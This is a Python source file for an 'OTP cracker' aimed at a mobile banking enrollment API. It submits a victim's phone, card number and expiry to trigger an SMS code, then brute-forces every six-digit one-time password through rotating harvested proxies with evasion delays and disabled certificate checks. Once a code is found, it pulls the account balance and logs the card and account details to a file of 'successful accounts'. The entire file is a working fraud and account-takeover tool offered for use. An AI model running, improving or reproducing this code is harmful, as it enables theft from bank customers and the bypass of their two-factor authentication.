import asyncio
import json
import random
import time
import sys
import os
import platform

# Fix Windows FD limit for high concurrency
if platform.system() == 'Windows':
    asyncio.set_event_loop_policy(asyncio.WindowsProactorEventLoopPolicy())

# Add parent directory to path to allow importing enrollment_cracker
sys.path.append(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

import httpx

# Import from existing modules
# enrollment_cracker.config# Import from existing modules
from config import (
    MOBILE_API_URL, MOBILE_HEADERS, MOBILE_API_USER_AGENTS,
    OTP_TARGET_PHONE, OTP_TARGET_CARD, OTP_TARGET_EXPIRY,
    OTP_CONCURRENCY, OTP_RANGE_START, OTP_RANGE_END, SSL_CTX, ACCOUNTS_URL
)
from proxy_manager import ProxyManager
from utils import (
    format_phone_mobile, generate_mb_model, generate_stamp
)
from logger import log_error, log_success, log_info, log_api_response
from comprehensive_logger import start_comprehensive_logging, stop_comprehensive_logging
from github_updater import GitHubUpdater

# Disable SSL Warnings
import warnings
warnings.filterwarnings("ignore", category=ResourceWarning)
warnings.filterwarnings("ignore", category=DeprecationWarning)
# Silence asyncio "Unclosed connector" errors
warnings.filterwarnings("ignore", message="Unclosed connector")
warnings.filterwarnings("ignore", message="Unclosed client session")




class OTPCracker:
    def __init__(self):
        self.proxy_manager = None # Initialized in run_attack
        self.otp_id = None
        self.trigger_cookies = None
        self.stop_event = asyncio.Event()
        self.success_code = None
        self.attempts = 0            # Total started
        self.completed_attempts = 0  # Total finished (responses received)
        self.errors = 0              # Total network errors
        self.current_code = "000000"
        self.start_time = None
        self.github_updater = GitHubUpdater()
        self.last_github_update = time.time()
        
        # Target Details (to be filled by user)
        self.target_phone = None
        self.target_card = None
        self.target_expiry = None

    def get_user_input(self):
        """Prompt user for target details."""
        print("\n========================================")
        print("   [+] OTP CRACKER - TARGET SETUP")
        print("========================================")
        
        while not self.target_phone:
            default = OTP_TARGET_PHONE
            val = input(f" >> Enter Phone Number [Default: {default}]: ").strip()
            if not val: val = default
            
            # Remove all spaces first
            clean_val = val.replace(" ", "").replace("-", "")
            if len(clean_val) == 10 and clean_val.startswith("0"):
                 # Format as "0700000000
                 self.target_phone = f"{clean_val[:4]} {clean_val[4:]}"
            elif len(clean_val) >= 9:
                 self.target_phone = val # Trust user if non-standard
            
        while not self.target_card:
            default = OTP_TARGET_CARD
            val = input(f" >> Enter Card Number [Default: {default}]: ").strip().replace(" ", "")
            if not val: val = default
            if len(val) == 16 and val.isdigit(): self.target_card = val
            
        while not self.target_expiry:
            default = OTP_TARGET_EXPIRY
            val = input(f" >> Enter Expiry [Default: {default}]: ").strip()
            if not val: val = default
            # Allow 12/26 or 12/26/
            if "/" in val and len(val) >= 5: self.target_expiry = val[:5]
            
        print("-" * 40)
        print(f"Target: {self.target_phone} | {self.target_card} | {self.target_expiry}")
        print("-" * 40 + "\n")

    async def trigger_otp(self):
        """Step 1: Send Card+Phone to trigger SMS and get otpId."""
        print("  [.]  Initialized Trigger Step...")
        log_info("OTP", "Trigger", "Requesting OTP from server...")
        
        # Use a fresh proxy for the trigger
        proxy = self.proxy_manager.get_proxy_sync()
        if not proxy:
            log_error("OTP", "Trigger", "No proxies available! Trying Direct...")
            proxy_url = None
        else:
            # curl_cffi expects: scheme://user:pass@host:port
            proxy_url = proxy.get('https') # Assuming proxy_manager returns {'http': '...', 'https': '...'}
        
        # Try multiple expiry formats (e.g., 12/29 vs 1229)
        expiry_formats = [self.target_expiry]
        if '/' in self.target_expiry:
            expiry_formats.append(self.target_expiry.replace('/', ''))

        for expiry in expiry_formats:
            print(f"  [>]  [{time.strftime('%H:%M:%S')}] Trying Expiry Format: {expiry}", flush=True)
            
            # Match headers from successful logs
            headers = MOBILE_HEADERS.copy()
            headers['Spec-Revision'] = '29200428' 
            # headers['User-Agent'] ... curl_cffi handles this via impersonate

            # --- STEP 1: Fetch Real mb_model from Server (Multi-Session Concurrent) ---
            print(f"  [>]  [{time.strftime('%H:%M:%S')}] Methods: Multi-Session Concurrent Fetching for mb_model...", flush=True)
            mb_model = None
            
            # RACE: Launch 10 concurrent requests with different proxies
            # The first one to return a valid model wins.
            
            pending_tasks = []
            
            async def fetch_model_attempt(idx):
                # Small random delay to avoid exact simul-burst detection
                await asyncio.sleep(random.uniform(0.1, 1.0))
                
                # Get fresh proxy
                current_proxy_url = None
                if self.proxy_manager:
                    prox = self.proxy_manager.get_proxy_sync() # Note: sync call, but it's fast
                    if prox: current_proxy_url = prox.get('https')
                
                # If no proxy and not allowing direct, this task fails.
                # But we might allow direct if configured. Assuming strictly proxy for now if manager exists.
                
                try:
                    # Use httpx.AsyncClient instead of AsyncSession
                    # Remove impersonate="chrome120"
                    # httpx 0.28.1 supports proxy=... kwarg
                    async with httpx.AsyncClient(timeout=20, proxy=current_proxy_url, headers=headers, verify=False) as session:
                        # print(f"    [D] Task {idx} trying {current_proxy_url}...", flush=True)
                        resp_init = await session.get(MOBILE_API_URL)
                        
                        if resp_init.status_code == 200:
                            res_json = json.loads(resp_init.text)
                            if res_json.get('result') == 0:
                                for inp in res_json.get('step', {}).get('inputs', []):
                                    if inp.get('id') == 'mb_model':
                                        val = inp.get('value')
                                        if val: return val
                                        
                        # POST Fallback
                        init_payload = {'language': 'en', 'locale': 'en', 'stamp': generate_stamp()}
                        resp_post = await session.post(MOBILE_API_URL, data=init_payload)
                        if resp_post.status_code == 200:
                            res_json = json.loads(resp_post.text)
                            if res_json.get('result') == 0:
                                for inp in res_json.get('step', {}).get('inputs', []):
                                    if inp.get('id') == 'mb_model':
                                        val = inp.get('value')
                                        if val: return val
                except:
                    pass
                return None

            # Launch tasks
            tasks = [asyncio.create_task(fetch_model_attempt(i)) for i in range(10)]
            
            # Wait for first success
            for future in asyncio.as_completed(tasks):
                try:
                    res = await future
                    if res:
                        mb_model = res
                        # Cancel others
                        for t in tasks: t.cancel()
                        break
                except: pass
            
            # Cleanup
            for t in tasks: 
                if not t.done(): t.cancel()

            if not mb_model: 
                print(f"  [!]  [{time.strftime('%H:%M:%S')}] Could not fetch real mb_model (All concurrent attempts failed). Using generator.", flush=True)
                mb_model = generate_mb_model()
            else: 
                print(f"  [+]  [{time.strftime('%H:%M:%S')}] Fetched Real mb_model: {mb_model[:15]}...", flush=True)



            payload = {
                "language": "en", "locale": "en", "timeZone": "GMT+02:00", 
                "param.ext_phone": self.target_phone,
                "param.ext_cardNumber": self.target_card,
                "param.ext_cardExpiryDate": expiry,
                "param.mb_model": mb_model,
                "localeSource": "failed", "stamp": generate_stamp()
            }
            
            if 'X-Requested-With' in headers: del headers['X-Requested-With']

            while not self.stop_event.is_set():
                try:
                    # PROXY ROTATION FOR TRIGGER
                    # If this is not the first attempt, try to get a new proxy if available
                    
                    current_proxy_url = None
                    if self.proxy_manager:
                        fresh_proxy = self.proxy_manager.get_proxy_sync()
                        if fresh_proxy:
                            current_proxy_url = fresh_proxy.get('https')
                            print(f"  [>]  Using Proxy for Trigger: {current_proxy_url}", flush=True)
                    
                    print(f"  [>]  [{time.strftime('%H:%M:%S')}] Sending OTP Trigger Request...", flush=True)
                    
                    async with httpx.AsyncClient(timeout=60, proxy=current_proxy_url, headers=headers, verify=False) as session:
                        resp = await session.post(MOBILE_API_URL, data=payload)
                        print(f"  [<]  [{time.strftime('%H:%M:%S')}] Trigger Status: {resp.status_code}", flush=True)
                        text = resp.text
                        if resp.status_code == 200:
                            log_api_response(self.target_phone, self.target_card, expiry, resp.status_code, text)
                            try:
                                data = json.loads(text)
                                print(f"  [?]  [{time.strftime('%H:%M:%S')}] Trigger Body: {text[:100]}...", flush=True)
                                def find_otp_id(obj):
                                    if isinstance(obj, dict):
                                        for k, v in obj.items():
                                            if k == 'id' and v == 'int_otpId': return obj.get('value')
                                            res = find_otp_id(v)
                                            if res: return res
                                    elif isinstance(obj, list):
                                        for item in obj:
                                            res = find_otp_id(item)
                                            if res: return res
                                
                                self.otp_id = find_otp_id(data)
                                if self.otp_id:
                                    log_success("OTP", "Trigger", f"Captured OTP ID: {self.otp_id}")
                                    print(f"  [+]  Captured OTP ID: {self.otp_id}", flush=True)
                                    return True

                                break 
                            except Exception:
                                break
                        elif resp.status_code >= 500:
                            await asyncio.sleep(5)
                            continue
                        else:
                            break
                except asyncio.CancelledError:
                    return
                except Exception as e:
                    print(f"  [!]  [{time.strftime('%H:%M:%S')}] Trigger Error: {e}", flush=True)
                    await asyncio.sleep(5)
                    continue
        
        return False


    async def _check_code(self, code, sem):
        try:
            async with sem:
                while not self.stop_event.is_set():
                    if self.stop_event.is_set(): return

                    payload = {
                        "language": "en",
                        "locale": "en",
                        "timeZone": "GMT+01:00",
                        "param.int_otpId": self.otp_id,
                        "param.int_otp": code,
                        "param.mb_deviceId": "4275917e-74b3-4112-8121-1f92e2706a7f",
                        "param.int_extClientId": "100013281738", 
                        "param.mb_model": generate_mb_model(),
                        "localeSource": "failed",
                        "stamp": generate_stamp()
                    }
                    
                    headers = MOBILE_HEADERS.copy()
                    # headers['User-Agent'] ... curl_cffi handles

                    try:
                        # Rotate proxies
                        proxy_url = None
                        if self.proxy_manager:
                            proxies = self.proxy_manager.get_proxy_sync()
                            if proxies:
                                proxy_url = proxies.get('https') or proxies.get('http')

                        async with httpx.AsyncClient(timeout=4, proxy=proxy_url, headers=headers, verify=False) as session:
                             # session.headers = headers # Already set in init

                             resp = await session.post(MOBILE_API_URL, data=payload)
                             text = resp.text
                             
                             # Definitive Success/Failure from Server
                             self.completed_attempts += 1
                             self.current_code = code
                             
                             # Log if result is NOT 1 (Wrong Code), or Sample every 100
                             try:
                                 res_json = json.loads(text)
                                 res_code = res_json.get('result')
                                 
                                 # LOGGING: Back to 500 to save speed
                                 if res_code != 1 or self.completed_attempts % 500 == 0:
                                     log_api_response(self.target_phone, self.target_card, f"CODE:{code}", resp.status_code, text)

                                 if resp.status_code == 200:
                                     if res_code == 0 or "success" in text.lower():
                                         log_success("OTP", "CRACKED", f"Valid Code Found: {code}")
                                         self.success_code = code
                                         print(f"\n\n  🎉 SUCCESS! OTP CODE FOUND: {code}\n", flush=True)
                                         
                                         # Fetch balance
                                         await self.fetch_balance()
                                         
                                         self.stop_event.set()
                                         return
                                     elif "blocked" in text.lower() or res_code == 123:
                                         # Result 123 often means "Invalid Parameters" or "Expired Session"
                                         log_error("OTP", "Block", f"Account blocked or Session Expired at code {code}. Response: {text[:100]}")
                                         self.stop_event.set()
                                         return
                                     elif res_code != 1:
                                         # Any other result is suspicious (e.g. 404, 500, or unknown code). Log it but don't stop unless sure.
                                         log_error("OTP", "Unknown", f"Unexpected Result {res_code} for code {code}: {text[:100]}")
                             except Exception as e:
                                 # Log parsing errors (could be HTML block page)
                                 if self.completed_attempts % 50 == 0:
                                     log_error("OTP", "ParseError", f"Code {code}: {str(e)} | Resp: {text[:50]}")
                             
                             return 

                    except (asyncio.TimeoutError, OSError, httpx.RequestError) as e:
                        # Network Error / DNS Error / Internet Drop
                        self.errors += 1
                        
                        # Log detail every 50 errors to diagnose the exact cause (DNS vs Timeout vs Reset)
                        if self.errors % 50 == 0:
                             pass
                            # log_error("OTP", "NetFail", f"Error on {code}: {str(e)}")
                        
                        await asyncio.sleep(0.5)
                        continue
                    except asyncio.CancelledError:
                        return
                    except Exception:
                        # Generic unexpected error, wait a bit and retry
                        self.errors += 1
                        await asyncio.sleep(1)
                        continue
        except asyncio.CancelledError:
            return

    async def fetch_balance(self):
        """Fetch account balance after successful OTP crack."""
        try:
            print(f"\n  [>]  Fetching Account Balance...", flush=True)
            
            # Get a working proxy
            proxy_url = None
            if self.proxy_manager:
                proxies = self.proxy_manager.get_proxy_sync()
                if proxies:
                    proxy_url = proxies.get('https') or proxies.get('http')
            
            headers = MOBILE_HEADERS.copy()
            
            
            async with httpx.AsyncClient(timeout=15, proxy=proxy_url, headers=headers, verify=False) as session:
                resp = await session.get(ACCOUNTS_URL)
                text = resp.text
                
                if resp.status_code == 200:
                    try:
                        data = json.loads(text)
                        if "accounts" in data and len(data["accounts"]) > 0:
                            balance = data["accounts"][0].get("balance", "N/A")
                            currency = data["accounts"][0].get("currency", "DZD")
                            account_number = data["accounts"][0].get("accountNumber", "N/A")
                            
                            print(f"\n  {'='*50}", flush=True)
                            print(f"  💰 BALANCE: {balance} {currency}", flush=True)
                            print(f"  📱 Account: {account_number}", flush=True)
                            print(f"  {'='*50}\n", flush=True)
                            
                            log_success("OTP", "BALANCE", f"Balance: {balance} {currency} | Account: {account_number}")
                            
                            # Save to file
                            with open("logs/successful_accounts.txt", "a") as f:
                                f.write(f"{time.strftime('%Y-%m-%d %H:%M:%S')} | Phone: {self.target_phone} | Card: {self.target_card} | Balance: {balance} {currency} | Account: {account_number}\n")
                            
                            return balance
                        else:
                            print(f"\n  [!] Balance Check: No accounts found in response.", flush=True)
                    except Exception as e:
                        print(f"\n  [!] Balance Check: JSON Parse Error. Response: {text[:100]}... | Error: {e}", flush=True)
                else:
                    print(f"\n  [!] Balance Check Failed. Status: {resp.status_code}", flush=True)
        except Exception as e:
            print(f"\n  [!] Balance Check Error: {e}", flush=True)
        
        return None





    async def run_attack(self):
        if not self.proxy_manager: self.proxy_manager = ProxyManager()
        
        try:
            # Step 1: Trigger using a fresh session
            if not self.otp_id:
                if not await self.trigger_otp(): return
            
            log_info("OTP", "Start", f"Starting brute force on {self.otp_id}...")
            self.start_time = time.time()
            
            # Revert to sequential range as requested by the user
            codes = [f"{i:06d}" for i in range(OTP_RANGE_START, OTP_RANGE_END + 1)]
            
            global_sem = asyncio.Semaphore(OTP_CONCURRENCY)
            
            # Background reporting task (every 3 seconds as requested)
            async def report_status():
                last_reported_completed = 0
                while not self.stop_event.is_set() and self.completed_attempts < len(codes):
                    await asyncio.sleep(3)
                    speed = (self.completed_attempts - last_reported_completed) / 3
                    percent = (self.completed_attempts / len(codes)) * 100
                    
                    # Added Error Counter (E:) to visualize network quality
                    sys.stdout.write(f"\r  ⚡ Cracking... {self.completed_attempts}/{len(codes)} ({percent:.2f}%) | Last: {self.current_code} | Speed: {speed:.0f} req/s | E: {self.errors}")
                    sys.stdout.flush()
                    
                    last_reported_completed = self.completed_attempts
                    
                    # Update GitHub every 5 minutes
                    if time.time() - self.last_github_update > 300:
                        try:
                            self.github_updater.update()
                            self.last_github_update = time.time()
                        except:
                            pass
            
            reporter = asyncio.create_task(report_status())

            tasks = []
            for i, code in enumerate(codes):
                if self.stop_event.is_set(): break
                self.attempts += 1
                
                # Direct task creation, sessions are managed inside _check_code per request
                tasks.append(asyncio.create_task(self._check_code(code, global_sem)))
                
                # Keep a healthy buffer but don't overwhelm memory
                if len(tasks) >= (OTP_CONCURRENCY * 2):
                    # Efficient pruning of finished tasks
                    done, pending = await asyncio.wait(tasks, timeout=0.01)
                    tasks = list(pending)
            
            if tasks: await asyncio.gather(*tasks)
            self.stop_event.set()
            await reporter

        finally:
            pass
            # Cleanly close all sessions and connectors
            # for s in sessions: await s.close() # No longer needed
            # for c in connectors: await c.close() # No longer needed

        log_info("OTP", "Done", f"Attack finished. Code found: {self.success_code}")



if __name__ == "__main__":
    # Start comprehensive logging
    comp_logger = start_comprehensive_logging()
    
    try:
        # 1. Auto-Harvest Proxies
        from proxy_harvester import harvest_proxies
        print("\n[>] Harvesting proxies...")
        harvest_proxies()
    except Exception as e:
        print(f"Warning: Proxy harvest failed: {e}")

    # 2. Run Cracker
    cracker = OTPCracker()
    try:
        # Use defaults from config instead of prompting
        cracker.target_phone = OTP_TARGET_PHONE
        cracker.target_card = OTP_TARGET_CARD
        cracker.target_expiry = OTP_TARGET_EXPIRY
        
        print("\n========================================")
        print("   [+] OTP CRACKER - TARGET SETUP")
        print("========================================")
        print(f"Target: {cracker.target_phone} | {cracker.target_card} | {cracker.target_expiry}")
        print("-" * 40 + "\n")
        
        asyncio.run(cracker.run_attack())
        
        # Final GitHub update
        print("\n[>] Pushing final update to GitHub...")
        cracker.github_updater.update(force=True)
        
    except KeyboardInterrupt:
        print("\n[!] Interrupted by user")
        # Push update on interrupt
        try:
            cracker.github_updater.update(force=True)
        except:
            pass
    finally:
        # Stop comprehensive logging
        stop_comprehensive_logging()
